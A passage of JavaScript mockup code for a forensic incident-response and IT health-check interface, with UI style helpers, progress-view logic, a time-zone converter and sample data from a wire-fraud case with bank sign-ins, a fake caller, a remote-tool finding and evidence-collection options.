    Authority: 'by Northwind Shelters (client engagement letter), 25 Nov 2026', Sources: 38, Definitions: '2026.11.29.3', Plan: [{ Id: 'TC-MAC-NET-0001', Name: 'Downloads quarantine database' }, { Id: 'TC-MAC-BRW-0001', Name: 'Safari history' }],
    FullDiskAccess: 'no', FdaOff: true, Admin: true, IsRoot: false, CanPrompt: true, OnTarget: false, FreeGB: 98, OsVersion: '15.1', Computer: 'Northwind-MBP' },
  status: { Run: 'x', State: 'running', Count: 38, Done: 22, Current: 'Install log', Stage: 'files', Seconds: 100, Stopping: false, Profile: 'Wire fraud', Users: ['sam'], LogDays: 7, Admin: true, Live: true,
    Recent: [{ Name: 'Downloads quarantine database', Status: 'collected' }, { Name: 'Chrome history', Status: 'collected' }, { Name: 'Safari history', Status: 'denied' }, { Name: 'Launch agents and daemons', Status: 'collected' }, { Name: 'Install log', Status: 'running' }] },
  result: { Files: 412, MB: 118, ManifestSha256: 'b9b650ec3b11aa8acf072c4e8ef470125d180b8ae7b10bbf1b36ee850cdc546a', CaseName: 'NORTHWIND-MBP', Os: 'macos', FdaDenied: true, Counts: { collected: 27, partial: 2, denied: 3, absent: 5, skipped: 1, failed: 0 },
    Denied: [{ Name: 'Safari history' }, { Name: 'Privacy permission databases (TCC)' }, { Name: 'Messages' }], Partial: [{ Name: 'System log', Why: 'a fixed filter over 7 days, not the whole log' }, { Name: 'Chrome history', Why: 'copied while in use; not atomic' }] }
};
var ICONS = {
  verify: 'M12 2l8 4v6c0 5-3.5 8.5-8 10-4.5-1.5-8-5-8-10V6zM8.5 12l2.5 2.5 4.5-5',
  collect: 'M12 3v12M7 10l5 5 5-5M4 19h16',
  library: 'M4 4h5v16H4zM10 4h4v16h-4zM15.5 4.5l4-1 3.2 15.5-4 1z',
  home: 'M3 11l9-7 9 7v9a1 1 0 0 1-1 1h-5v-6H9v6H4a1 1 0 0 1-1-1z',
  health: 'M22 12h-4l-3 9L9 3l-3 9H2',
  usage: 'M12 3a9 9 0 1 0 0 18a9 9 0 1 0 0-18M12 7v5l3 2',
  evidence: 'M4 8h16M4 16h16M6.5 8a1.5 1.5 0 1 0 3 0a1.5 1.5 0 1 0-3 0M6.5 16a1.5 1.5 0 1 0 3 0a1.5 1.5 0 1 0-3 0',
  caseT: 'M4 6h16M4 12h10M4 18h13',
  fraud: 'M12 3l8 4v5c0 5-3.5 8-8 9-4.5-1-8-4-8-9V7z',
  offline: 'M5 4h14a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V6a2 2 0 0 1 2-2zM8 20h8M12 16v4',
  checks: 'M12 3a9 9 0 1 0 0 18a9 9 0 1 0 0-18M12 11v6M12 7.5v.5',
  reports: 'M3 7h18M3 12h18M3 17h12',
  cases: 'M3 7h6l2 2h10v10H3z',
  upd: 'M21 12a9 9 0 1 1-3-6.7M21 4v5h-5M12 8v5l3 2',
  diag: 'M14.7 6.3a4 4 0 0 0-5.4 5.4L3 18l3 3 6.3-6.3a4 4 0 0 0 5.4-5.4l-2.6 2.6-2.4-.6-.6-2.4z',
  email: 'M4 6h16v12H4zM4 7l8 6 8-6',
  settings: 'M12 9a3 3 0 1 0 0 6a3 3 0 1 0 0-6M19 12h2M3 12h2M12 3v2M12 19v2M17 7l1.4-1.4M5.6 18.4L7 17M17 17l1.4 1.4M5.6 5.6L7 7'
};
var PILL = {
  red: 'background: #ffe5e3; color: #a11b12;',
  orange: 'background: #fff4e5; color: #8a4b00;',
  green: 'background: #e3f6e8; color: #1c6b31;',
  blue: 'background: #e8f1fc; color: #0858b3;',
  gray: 'background: #e3e3e8; color: #000000;'
};
function pill(kind) { return 'flex: none; align-self: flex-start; font-size: 12px; font-weight: 600; letter-spacing: 0.02em; padding: 3px 10px; border-radius: 999px; white-space: nowrap; ' + PILL[kind]; }
function seg(on) { return 'min-height: 36px; padding: 0 16px; border-radius: 999px; border: 0; font-weight: 600; font-size: 14px; ' + (on ? 'background: #ffffff; color: #000000; box-shadow: 0 1px 2px rgba(0,0,0,0.12);' : 'background: transparent; color: #3c3c43;'); }
function chip(on) { return 'min-height: 36px; padding: 0 14px; border-radius: 999px; font-weight: 600; font-size: 14px; ' + (on ? 'border: 1px solid #0a6cdb; background: #0a6cdb; color: #ffffff;' : 'border: 1px solid #c6c6c8; background: #ffffff; color: #000000;'); }
function dot(color) { return 'width: 8px; height: 8px; border-radius: 999px; flex: none; background: ' + color + ';'; }
function primary(enabled) { return 'min-height: 44px; padding: 0 22px; border-radius: 999px; border: 0; font-weight: 600; ' + (enabled ? 'background: #0a6cdb; color: #ffffff;' : 'background: #e3e3e8; color: #6c6c70;'); }
// ---------- Incident trace run page (shared with the app: app.js passes the real progress in) ----------
// Five phases, the way scan tools show milestones (done = check, running = blue, waiting = grey).
var F_PHASES = [
  { name: 'Windows evidence', rx: /Event logs|Windows probes|antivirus reports|evidence model|Defender detections|artifact hashing|Tamper|Malwarebytes|Security software/i },
  { name: 'Banking and sign-ins', rx: /Banking|Bank-session|RSA/i },
  { name: 'Deleted files and disk', rx: /Deleted files|toolkit integrity|Raw NTFS|File-system timeline|SRUM/i },
  { name: 'Browsers and email', rx: /Browser|SQLite|SQLECmd|CCL|Hindsight|Outlook|Pagefile/i },
  { name: 'Report and evidence', rx: /current scans|Compress|Master PDF|Evidence package/i }
];
function fmtSecs(n) { n = Math.max(0, Math.round(n || 0)); if (n < 60) { return n + ' s'; } var m = Math.floor(n / 60); if (m < 60) { return m + ' min'; } return Math.floor(m / 60) + ' h ' + (m % 60) + ' min'; }
var RUN_OK = { Done: 1, Partial: 1, Failed: 1, Skipped: 1, Unavailable: 1 };
function runMark(status, current) {
  var base = 'flex: none; width: 20px; height: 20px; border-radius: 999px; display: flex; align-items: center; justify-content: center; font-size: 12px; font-weight: 700; ';
  if (status === 'Done') { return [base + 'background: #34c759; color: #ffffff;', '✓']; }
  if (status === 'Partial') { return [base + 'background: #ff9500; color: #ffffff;', '!']; }
  if (status === 'Failed') { return [base + 'background: #ff3b30; color: #ffffff;', '×']; }
  if (status === 'Running') { return [base + 'background: #0a6cdb; color: #ffffff; box-shadow: 0 0 0 4px #d6e6fa;', '•']; }
  if (status === 'Skipped' || status === 'Unavailable') { return [base + 'background: #e5e5ea; color: #8e8e93;', '–']; }
  return [base + 'border: 2px solid #d1d1d6; box-sizing: border-box; color: transparent;', ''];
}
// stages: [{name, status, percent, note, detail, seconds}]; m: {title, sub, pct, state ('running'|'done'|'failed'|'stopped'), stateText, left, log, open, onToggle(name), listStyle}
function tcRunView(stages, m) {
  var running = stages.filter(function (x) { return x.status === 'Running'; })[0] || null;
  var doneN = stages.filter(function (x) { return RUN_OK[x.status]; }).length;
  var phases = F_PHASES.map(function (ph) {
    var mine = stages.filter(function (x) { return ph.rx.test(x.name); });
    var fin = mine.filter(function (x) { return RUN_OK[x.status]; }).length;
    var bad = mine.some(function (x) { return x.status === 'Failed' || x.status === 'Partial'; });
    var st = !mine.length ? 'Skipped' : (fin === mine.length ? (bad ? 'Partial' : 'Done') : (mine.some(function (x) { return x.status === 'Running'; }) || fin > 0 ? 'Running' : 'Waiting'));
    var mk = runMark(st);
    return { name: ph.name, sub: !mine.length ? 'not selected' : fin + ' of ' + mine.length + ' steps', mark: mk[0], markText: mk[1],
      style: 'display: flex; align-items: center; gap: 10px; padding: 8px 10px; border-radius: 10px; min-width: 0; ' + (st === 'Running' ? 'background: #e8f1fc;' : 'background: #f2f2f7;') };
  });
  var rows = stages.map(function (x) {
    var cur = x.status === 'Running'; var open = m.open === x.name; var mk = runMark(x.status, cur);
    var right = cur ? (x.percent != null ? x.percent + '% · ' : '') + fmtSecs(x.seconds) : (RUN_OK[x.status] && x.status !== 'Skipped' && x.status !== 'Unavailable' ? fmtSecs(x.seconds) : (x.status === 'Waiting' ? '' : (x.status === 'Unavailable' ? 'not available' : 'skipped')));
    var note = cur ? (x.note || '') : (open ? (x.detail || x.note || 'No details recorded for this step.') : ((x.status === 'Partial' || x.status === 'Failed') ? (x.detail || '') : ''));
    return { name: x.name, right: right, mark: mk[0], markText: mk[1], note: note, hasNote: !!note, open: open,
      nameStyle: 'font-size: 14px; ' + (cur ? 'font-weight: 600; color: #0858b3;' : (x.status === 'Waiting' || x.status === 'Skipped' ? 'color: #6c6c70;' : 'color: #000000;')),
      rowStyle: 'display: flex; align-items: flex-start; gap: 12px; width: 100%; min-height: 38px; padding: 9px 18px; border: 0; border-bottom: 1px solid #f2f2f7; text-align: left; ' + (cur ? 'background: #f3f8fe;' : 'background: transparent;'),
      toggle: function () { m.onToggle(open ? '' : x.name); } };
  });
  var issues = stages.filter(function (x) { return x.status === 'Partial' || x.status === 'Failed'; }).map(function (x) {
    return { name: x.name + '.\u00a0', detail: (x.detail || '').slice(0, 260), label: x.status === 'Failed' ? 'FAILED' : 'PARTIAL', pill: pill(x.status === 'Failed' ? 'red' : 'orange') };
  });
  var st = m.state || 'running';
  var lab = { running: 'RUNNING', done: 'FINISHED', failed: 'DID NOT FINISH', stopped: 'STOPPED', stopping: 'STOPPING' }[st] || 'RUNNING';
  var pk = { running: 'blue', done: 'green', failed: 'red', stopped: 'orange', stopping: 'orange' }[st] || 'blue';
  var pct = Math.max(0, Math.min(100, Math.round(m.pct || 0)));
  return {
    fRunTitle: m.title, fRunSub: m.sub, fStateLabel: lab, fStatePill: pill(pk), fPct: pct, fPctText: pct + '%',
    fBar: 'height: 100%; border-radius: 999px; transition: width 0.6s ease; width: ' + pct + '%; background: ' + (st === 'failed' ? '#ff3b30' : (st === 'done' ? '#34c759' : (st === 'stopped' || st === 'stopping' ? '#ff9500' : '#0a6cdb'))) + ';',
    fPhases: phases, fStages: rows, fStepCount: doneN + ' of ' + stages.length + ' finished' + (m.left && st === 'running' ? ' · about ' + m.left + ' left' : ''),
    fListStyle: m.listStyle || 'max-height: 520px; overflow-y: auto;',
    fNowName: running ? running.name : (st === 'running' ? 'Between steps …' : (st === 'done' ? 'All steps finished' : 'Nothing running')),
    fNowNote: running ? (running.note || 'Working. This step cannot report its own progress; the bar is estimated from its usual time.') : (m.stateText || ''),
    fNowBar: 'height: 100%; border-radius: 999px; background: #0a6cdb; width: ' + (running && running.percent != null ? running.percent : 0) + '%;',
    fNowTime: running ? fmtSecs(running.seconds) + ' in this step' : '',
    fIssues: issues, fNoIssues: !issues.length, fLog: m.log || 'Waiting for the collector …',
    fState: m.stateText || '', fStateStyle: 'font-size: 13px; line-height: 18px; ' + (st === 'failed' ? 'color: #c41e1e;' : (st === 'done' ? 'color: #1c6b31;' : 'color: #3c3c43;'))
  };
}
function secondary(enabled) { return 'min-height: 44px; padding: 0 20px; border-radius: 999px; font-weight: 600; ' + (enabled ? 'border: 1px solid #c6c6c8; background: #ffffff; color: #000000;' : 'border: 1px solid #e5e5ea; background: #ffffff; color: #8e8e93;'); }
function msgStyle(kind) { return 'font-size: 14px; ' + (kind === 'err' ? 'color: #a11b12;' : (kind === 'ok' ? 'color: #1c6b31;' : 'color: #3c3c43;')); }
function copy(o) { var r = {}; for (var k in o) { r[k] = o[k]; } return r; }
function selRowStyle(on) { return 'width: 100%; display: flex; gap: 12px; align-items: center; min-height: 60px; padding: 8px 20px; border: 0; border-top: 1px solid #e5e5ea; text-align: left; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;'); }

// ---------- IT health check (Health-Wizard.ps1) ----------
var HC_CARDS = [
  ['Performance', 'Performance & reliability', 'Slow start-up, crashes, freezes, blue screens, memory and disk load'],
  ['Security', 'Security health', 'Antivirus, firewall, encryption, admins, sign-in failures, risky settings'],
  ['Updates', 'Updates & software', 'Windows version support, update history and failures, old programs, drivers'],
  ['Hardware', 'Hardware & network', 'Disk health and space, battery, devices, Wi-Fi drops, router and DNS test']
];
var HC_SYS_OPTS = [
  ['Autoruns', 'Autoruns - every start-up item with its digital signature (adds 1 to 5 minutes)'],
  ['AccessChk', 'AccessChk - services an ordinary user could reconfigure (privilege-escalation check)'],
  ['SystemSummary', 'PsInfo and Coreinfo - system summary and processor security features'],
  ['Du', 'Du - largest folders, only when the system drive is low on space']
];
var HC_WIN_OPTS = [
  ['BatteryReport', 'Battery report (powercfg) - saved as battery-report.html with the results'],
  ['QuickNetworkTest', 'Quick network test - ping the router 10 times and look up www.microsoft.com'],
  ['OnlineUpdateSearch', 'Ask Windows Update which updates are missing (contacts Microsoft or your WSUS server; 1 to 5 minutes)'],
  ['WingetCheck', 'Check winget for program updates published by the makers (contacts the winget source)']
];
var HC_STEPS = {
  Performance: 'Reading reliability history, crashes and start-up times',
  Security: 'Reading Defender history and firewall profiles',
  Updates: 'Checking Windows Update history and installed programs',
  Hardware: 'Reading disk health, battery, Wi-Fi drops and the router test'
};
// Priorities and score rules from V7-Health-Report.ps1: Act now -35, Fix soon -20, Plan to fix -8, Worth a look -3.
var PRIORITY = { act: ['ACT NOW', 'red', 0], soon: ['FIX SOON', 'orange', 1], plan: ['PLAN TO FIX', 'blue', 2], look: ['WORTH A LOOK', 'gray', 3] };
var FINDINGS = [
  { id: 'f2', p: 'act', area: 'Security', title: 'ScreenConnect client installed and connected 731 times', text: 'Remote-control tool with no matching support ticket. Confirm who uses it, or remove it.', action: 'Needs a decision', source: 'Installed programs and the ScreenConnect event log', todo: 'Find out who set it up. If nobody claims it, uninstall it and change the passwords used on this computer.' },
  { id: 'f1', p: 'soon', area: 'Updates', title: 'Windows 11 Pro 24H2 support ended Oct 13, 2026', text: 'No more security updates. Upgrade to 25H2 through Windows Update.', action: 'In Fix-it script', source: 'Windows version and Microsoft lifecycle dates', todo: 'Run the Fix-it script with -Apply, or start the feature update from Windows Update.' },
  { id: 'f6', p: 'soon', area: 'Security', title: 'Security software was switched off during the period', text: 'Malwarebytes turned off Nov 2 10:41 AM; turned on again Nov 3 9:02 AM.', action: 'Check the timeline', source: 'Windows Security Center (Application log) and Defender log', todo: 'Find out who switched it off and why; check the timeline around that time.' },
  { id: 'f3', p: 'plan', area: 'Updates', title: 'Microsoft 365 Apps 3 updates behind', text: 'Current Channel build 18227; latest is 18324.', action: 'In Fix-it script', source: 'Click-to-Run configuration', todo: 'Run the Fix-it script, or File › Account › Update options › Update now.' },
  { id: 'f4', p: 'look', area: 'Security', title: 'Browser history cleared on Nov 2', text: 'Edge keeps nothing before 12:01 PM that day.', action: 'Recorded', source: 'Edge History database', todo: 'Nothing to fix. It is recorded in the report.' },
  { id: 'f5', p: 'look', area: 'Hardware', title: 'BitLocker status not readable for drive D:', text: 'Often normal for a removable drive.', action: 'Recorded', source: 'BitLocker WMI provider', todo: 'Nothing to fix if D: is a removable drive.' }
];
var SEC_PRODUCTS = [
  { type: 'Antivirus', name: 'Malwarebytes', state: 'ON', kind: 'green', defs: 'Up to date', path: 'C:\\Program Files\\Malwarebytes\\Anti-Malware\\mbam.exe', sig: 'Valid · Malwarebytes Inc', ok: true, note: 'Main antivirus' },
  { type: 'Antivirus', name: 'Microsoft Defender Antivirus', state: 'OFF (PASSIVE)', kind: 'gray', defs: 'Up to date', path: '%ProgramFiles%\\Windows Defender\\MsMpeng.exe', sig: 'Valid · Microsoft Windows', ok: true, note: 'Passive mode, as expected with another antivirus' },
  { type: 'Anti-spyware', name: 'Malwarebytes', state: 'ON', kind: 'green', defs: 'Up to date', path: 'C:\\Program Files\\Malwarebytes\\Anti-Malware\\mbam.exe', sig: 'Valid · Malwarebytes Inc', ok: true, note: '' },
  { type: 'Firewall', name: 'Windows Firewall', state: 'ON', kind: 'green', defs: '–', path: 'Built into Windows', sig: '', ok: true, note: 'No third-party firewall registered' }
];
var SEC_HISTORY = [
  { time: '2026-11-02 10:41:12', kind: 'OFF', k: 'orange', what: 'Malwarebytes turned off', src: 'Windows Security Center' },
  { time: '2026-11-02 10:41:15', kind: 'ON', k: 'green', what: 'Microsoft Defender real-time protection turned on', src: 'Defender log 5000' },
  { time: '2026-11-03 09:02:00', kind: 'ON', k: 'green', what: 'Malwarebytes turned on', src: 'Windows Security Center' }
];
var HC_LOG = [
  { at: 0, t: '21:31:02', text: 'Started on Windows 11 Pro 24H2 (26100.2605), administrator, PowerShell 5.1 FullLanguage' },
  { at: 22, t: '21:31:43', text: 'Performance & reliability done in 41 s' },
  { at: 28, t: '21:31:50', text: 'Autoruns signature check passed (Microsoft Corporation)', needsSys: 'Autoruns' },
  { at: 34, t: '21:32:06', text: 'BitLocker status not readable for drive D:', sub: 'Not found - often normal for a removable drive.', note: true },
  { at: 40, t: '21:32:31', text: 'Smart App Control is in evaluation mode', sub: 'Recorded for the report; nothing was blocked.', note: true },
  { at: 46, t: '21:32:48', text: 'Security software: 2 antivirus products registered with Windows Security Center (Malwarebytes on, Microsoft Defender passive)' },
  { at: 50, t: '21:32:55', text: 'Security software history: Malwarebytes turned off on Nov 2 at 10:41 AM', sub: 'Turned on again Nov 3 at 9:02 AM.', note: true },
  { at: 55, t: '21:33:10', text: 'Security health done' },
  { at: 78, t: '21:33:58', text: 'Updates & software done' },
  { at: 96, t: '21:34:30', text: 'Hardware & network done' },
  { at: 100, t: '21:34:41', text: 'Report saved to Reports\\Health on the tool drive' }
];

// ---------- Usage timeline (Usage-Wizard.ps1, V7-Usage-Summary.ps1) ----------
var U_USERS = { user2: '11/12/2026', user1: '11/23/2026', Administrator: '10/02/2026' };
var U_STEPS = ['Copying the app-usage database (SRUM)', 'Reading sign-in, lock and unlock events', 'Copying and reading browser history', 'Grouping websites by category', 'Writing the executive summary, timeline and PDF'];
var U_DAYS = [
  ['Mon', 'Nov 2', 5.8, 0.6], ['Tue', 'Nov 3', 6.4, 0.4], ['Wed', 'Nov 4', 3.1, 0.9], ['Thu', 'Nov 5', 6.0, 0.5], ['Fri', 'Nov 6', 5.2, 1.4],
  ['Mon', 'Nov 9', 6.6, 0.3], ['Tue', 'Nov 10', 5.9, 0.8], ['Wed', 'Nov 11', 6.2, 0.4], ['Thu', 'Nov 12', 4.4, 0.7]
];
var U_CATS = [['Work sites and Microsoft 365', 81], ['News / entertainment', 6], ['Video / streaming', 4], ['Shopping', 3], ['Banking / finance', 2], ['Social media', 2], ['Personal email', 1], ['Other', 1]];

// ---------- Evidence timeline (Evidence-Wizard.ps1) ----------
var EV_KINDS = ['Sign-in log (bank, vendor, Microsoft 365)', 'Calls and texts (phone carrier)', 'Known IP addresses and phone numbers', 'Statements (what people said or wrote)'];
var EV_EXTRA_FILES = [
  { name: 'Example Bank sign-ins page 2.png', size: 'PNG · 412 KB', kind: EV_KINDS[0], tz: 'Eastern', who: '' },
  { name: 'known-values.csv', size: 'CSV · 1 KB', kind: EV_KINDS[2], tz: 'This computer', who: '' }
];
var EV_ROWS = [
  { id: 'e1', src: 'Calls', time: '2026-11-02 10:03:00', what: 'Incoming call from 412-555-0142, 1 minute', ocr: false, pic: 'ATT-call-detail-Nov.pdf · page 2 · line 7' },
  { id: 'e2', src: 'Calls', time: '2026-11-02 1O:03:00', what: 'Incoming call from 412-555-0142, 99 minutes', ocr: true, low: true, pic: 'ATT-call-detail-Nov.pdf · page 2 · line 8' },
  { id: 'e3', src: 'Sign-in log', time: '2026-11-02 10:23:00', what: 'Password accepted · 203.0.113.30', ocr: true, pic: 'Example Bank sign-ins 11-02.png · line 1' },
  { id: 'e4', src: 'Sign-in log', time: '2026-11-02 10:36:00', what: 'Password accepted · Adaptive Authentication Login · 203.0.113.248', ocr: true, low: true, pic: 'Example Bank sign-ins 11-02.png · line 3' },
  { id: 'e5', src: 'Sign-in log', time: '2026-11-02 10:37:00', what: 'Token code accepted · 203.0.113.248', ocr: true, pic: 'Example Bank sign-ins 11-02.png · line 4' },
  { id: 'e6', src: 'Sign-in log', time: '2026-11-02 10:38:00', what: 'Logoff · 203.0.113.30', ocr: true, pic: 'Example Bank sign-ins 11-02.png · line 5' },
  { id: 'e7', src: 'Statement', time: '2026-11-02 10:05:00', what: 'user1: "The caller said he was from Example Bank fraud." (approximate)', ocr: false, pic: 'user1-statement.csv · row 2' }
];

// ---------- Case timeline (Case-Timeline.ps1, V72-Draft/Review/Publish) ----------
var ROWS = [
  { id: 'T05', time: '10:03–about 11:42 AM', record: 'Phone · fake caller', status: 'reviewed', hl: true,
    draft: '2 incoming calls from the fake Example Bank caller (412-555-0142), 1 minute and 99 minutes.',
    records: [{ t: '10:03', src: 'C01', text: 'Incoming 412-555-0142 · 1 min' }, { t: '10:03', src: 'C01', text: 'Incoming 412-555-0142 · 99 min' }] },
  { id: 'T07', time: '10:23–10:26 AM', record: 'Bank + laptop', status: 'reviewed',
    draft: 'Bank: password and token code accepted. Laptop: lid opened, unlocked 10:23:41, joins the office network; RSA app clicked 10:23:40–10:26:24 (±66 s).',
    records: [{ t: '10:23', src: 'B02', text: 'Password accepted · 203.0.113.30' }, { t: '10:23:41', src: 'Laptop', text: 'Unlocked (event 4801)' }, { t: '10:23:40', src: 'SRUM', text: 'RSA SecurID clicked or typed in' }] },
  { id: 'T13', time: '10:36 AM', record: 'Bank · attacker', status: 'new', hl: true,
    draft: 'Password accepted; "Adaptive Authentication Login". The 10:03 call from the fake Example Bank caller is in progress. Laptop: no keyboard input 10:34:41–10:39:03 (SRUM).',
    records: [{ t: '10:36', src: 'B02', text: 'Password accepted · 203.0.113.248' }, { t: '10:34:41', src: 'SRUM', text: 'No keyboard input until 10:39:03' }] },
  { id: 'T14', time: '10:36–10:40 AM', record: 'Bank + laptop', status: 'changed',
    draft: 'Bank: Logoff. Laptop: RSA app clicked 10:36:47–10:39:03 AM (±66 s); RSA app log entry 10:37:13; Typing in Edge 10:39:03–10:40:09 AM (±66 s).',
    edit: 'Bank: logoff (office). Laptop: RSA app clicked 10:36:47–10:39:03 (±66 s); RSA app log entry 10:37:13; typing in Edge resumes 10:39:03.',
    records: [{ t: '10:38', src: 'B02', text: 'Logoff · 203.0.113.30 · image 31 line 4' }, { t: '10:36:47', src: 'SRUM', text: 'RSA SecurID clicked or typed in' }, { t: '10:37:13', src: 'RSA log', text: 'App checks in · SecurIDOneClient log line 2214' }, { t: '10:39:03', src: 'SRUM', text: 'msedge.exe typing in' }] },
  { id: 'T15', time: '10:37 AM', record: 'Bank · attacker', status: 'new', hl: true,
    draft: 'Token code accepted. The 10:03 call from the fake Example Bank caller is in progress.',
    records: [{ t: '10:37', src: 'B02', text: 'Token code accepted · 203.0.113.248' }, { t: '10:03', src: 'C01', text: 'Call from 412-555-0142 still connected' }] },
  { id: 'T18', time: '11:07 AM', record: 'Bank email · attacker', status: 'new', hl: true,
    draft: 'ACH created (per Example Bank). The B02 records show the first entry from 203.0.113.248 at 10:36 AM.',
    records: [{ t: '11:07', src: 'B01', text: 'Example Bank email: ACH created' }, { t: '10:36', src: 'B02', text: 'First entry from 203.0.113.248' }] },
  { id: 'T19', time: '11:23:50 AM', record: 'Laptop', status: 'new',
    draft: 'Microsoft Edge update installs.',
    records: [{ t: '11:23:50', src: 'Laptop', text: 'MsiInstaller · Microsoft Edge update' }] }
];
// Report zones for the mockup (Nov 2026, after daylight saving ended): hours from Eastern.
var ZONE_OFFSET = { Eastern: 0, Central: -1, Mountain: -2, Arizona: -2, Pacific: -3, UTC: 5 };
function convertClock(text, off, refHour) {
  if (!off || !text) { return text; }
  var rx = /(^|[^\d:\/.])(\d{1,2}):(\d{2})(?::(\d{2}))?(\s?[AP]M)?(?![\d:])/g;
  var ms = []; var m;
  while ((m = rx.exec(text)) !== null) { ms.push({ idx: m.index + m[1].length, len: m[0].length - m[1].length, h: parseInt(m[2], 10), mi: m[3], sec: m[4], mer: m[5] || '' }); }
  var out = ''; var pos = 0;
  for (var i = 0; i < ms.length; i++) {
    var x = ms[i]; var mer = x.mer.trim(); var twentyFour = x.h > 12;
    if (!mer && !twentyFour && i + 1 < ms.length && ms[i + 1].mer && ms[i + 1].idx - (x.idx + x.len) <= 16) { mer = ms[i + 1].mer.trim(); }
    var h24 = twentyFour ? x.h : (mer ? (x.h % 12) + (mer === 'PM' ? 12 : 0) : (Math.abs(refHour - (x.h % 12)) <= Math.abs(refHour - (x.h % 12 + 12)) ? x.h % 12 : x.h % 12 + 12));
    var n = ((h24 + off) % 24 + 24) % 24;
    var rep;
    if (x.mer) { rep = ((n % 12) || 12) + ':' + x.mi + (x.sec ? ':' + x.sec : '') + ' ' + (n < 12 ? 'AM' : 'PM'); }
    else if (twentyFour) { rep = (n < 10 ? '0' : '') + n + ':' + x.mi + (x.sec ? ':' + x.sec : ''); }
    else { rep = ((n % 12) || 12) + ':' + x.mi + (x.sec ? ':' + x.sec : ''); }
    out += text.slice(pos, x.idx) + rep; pos = x.idx + x.len;
  }
  return out + text.slice(pos);
}
var DEFAULT_LABELS = { '412-555-0142': 'fake Example Bank caller', '203.0.113.248': 'attacker', '203.0.113.30': 'office' };

// ---------- Incident trace (Case-Wizard.ps1, Case-Progress.ps1, Get-V5ModuleCatalog) ----------
var F_STEP_NAMES = ['Case and people', 'Dates', 'Checks', 'Review and run', 'Progress'];
var F_CHECKS = [
  { id: 'Core', name: 'Browsers, all users, remote tools, ClickFix, proxies, known-bad files, RSA app', plain: 'Needed by most checks below.', on: true, locked: true },
  { id: 'Deep', name: 'Shadow copies for locked files, logged-off users, Sysinternals', plain: 'All logged.', on: true, sys: true },
  { id: 'MemoryCapture', name: 'Memory capture (RAM)', plain: 'Copies all of memory to the drive with WinPmem, after live response. Loads a signed driver for the capture and removes it after; Windows records that (System 7045). Off unless you choose it. Needs administrator and free space of RAM + 1 GB.', on: false },
  { id: 'Defender', name: 'Built-in Microsoft Defender custom scan of the scan folder', plain: 'No clean-up requested.', on: true },
  { id: 'Yara', name: 'Bundled YARA rules on the scan folder', plain: 'About 1,800 malware rules; the rule author is shown with every match.', on: false },
  { id: 'Deleted', name: 'Files deleted in the case period', plain: 'Change journal, file table and Recycle Bin. History, user files, temp files and programs are recovered where possible (Recycle Bin, shadow copies, free clusters); routine updates are summarized.', on: true },
  { id: 'Evtx', name: 'Save original event logs (.evtx)', plain: 'Original Windows log files for authorities.', on: true },
  { id: 'Seal', name: 'Compress and seal evidence', plain: 'Packed into ZIPs as the run goes (about 85% smaller). Every file is fingerprinted (SHA-256) and checked inside its ZIP before the loose copy is removed; chain-of-custody record.', on: true, locked: true },
  { id: 'RawNtfs', name: 'Raw NTFS copy and USN journal (traceCORE NTFS reader)', plain: 'Copy the file-system master table and change journal (shows when files such as the Edge history were changed or deleted).', on: true, kit: true },
  { id: 'MftTimeline', name: 'File-system timeline (MFTECmd)', plain: 'Build a file-system timeline from the master table copy.', on: true, kit: true, needs: 'RawNtfs' },
  { id: 'SrumCheck', name: 'SRUM cross-check (SrumECmd)', plain: 'Second, independent read of the app-usage database (SRUM).', on: true, kit: true },
  { id: 'Hindsight', name: 'Browser history deep parse (Hindsight)', plain: 'Full browser history, downloads and preferences (password and cookie stores excluded).', on: true, kit: true },
  { id: 'SqliteCarve', name: 'Deleted browser record carving (SQLite Dissect)', plain: 'Recover deleted browser history records from the database free space.', on: true, kit: true },
  { id: 'SqleParse', name: 'Browser database parse (SQLECmd)', plain: 'Standard parse of browser databases (cross-check).', on: true, kit: true },
  { id: 'CacheDecode', name: 'Browser cache decode (CCL)', plain: 'Decode the browser cache: pages that were loaded even if history was cleared.', on: true, kit: true },
  { id: 'Communications', name: 'Outlook and Teams (offline)', plain: 'Reads Outlook mailboxes and Teams chats in place (offline, no sign-in); exports only messages matching the incident rules.', on: true, kit: true },
  { id: 'MemoryRemnants', name: 'Pagefile memory-remnant search (bulk_extractor)', plain: 'Search the Windows page file for web addresses and email addresses left in memory (large, slow; needs bulk_extractor linked in Settings > Components).', on: false, kit: true }
];
var F_STAGES = [
  { name: 'Event logs and core evidence', always: true, w: 14 },
  { name: 'Third-party antivirus reports', always: true, w: 3 },
  { name: 'Retained Defender detections', always: true, w: 3 },
  { name: 'Tamper and missing-log review', always: true, w: 4 },
  { name: 'Malwarebytes logs and scan history', always: true, w: 3 },
  { name: 'Deleted files (case period)', id: 'Deleted', w: 8, detail: 'Files deleted in the case period with the exact time from the change journal; context files recovered; routine update activity summarized. Saved in deleted-files-v7.2\\ with SHA-256 for every recovered file.' },
  { name: 'Security software (Windows Security Center)', always: true, w: 3, detail: 'Antivirus, anti-spyware and firewall products Windows lists, their signatures, and every time security software was switched on, off, paused or changed, from 30 days before the case period.' },
  { name: 'Forensic toolkit integrity check', kit: true, w: 3 },
  { name: 'Raw NTFS copy and USN journal', id: 'RawNtfs', w: 10 },
  { name: 'File-system timeline (MFTECmd)', id: 'MftTimeline', w: 8 },
  { name: 'SRUM cross-check (SrumECmd)', id: 'SrumCheck', w: 5 },
  { name: 'Browser history deep parse (Hindsight)', id: 'Hindsight', w: 7 },
  { name: 'Deleted browser record carving (SQLite Dissect)', id: 'SqliteCarve', w: 6 },
  { name: 'Browser database parse (SQLECmd)', id: 'SqleParse', w: 4 },
  { name: 'Browser cache decode (CCL)', id: 'CacheDecode', w: 6 },
  { name: 'Outlook and Teams (offline)', id: 'Communications', w: 9 },
  { name: 'Pagefile memory-remnant search (bulk_extractor)', id: 'MemoryRemnants', w: 14 },
  { name: 'Compress raw copies', any: ['RawNtfs', 'MftTimeline', 'SrumCheck', 'MemoryRemnants'], w: 6, detail: 'The file table, hive, app-usage database and page file copies are packed into Evidence-NN-raw-copies.zip, every file checked against its fingerprint, then the loose copies are removed.' },
  { name: 'Master PDF report', always: true, w: 4 },
  { name: 'Evidence package and chain of custody', always: true, w: 5 }
];
var F_TERMS = 'officer2@examplebank.com; officer1@examplebank.com; examplebank.com; examplebank.com; donotreply@examplebank.com; Ashley Hernandez; 203.0.113.248; 412-555-0142';

// ---------- Offline examination (PE-Start.ps1) ----------
var O_DRIVES = [
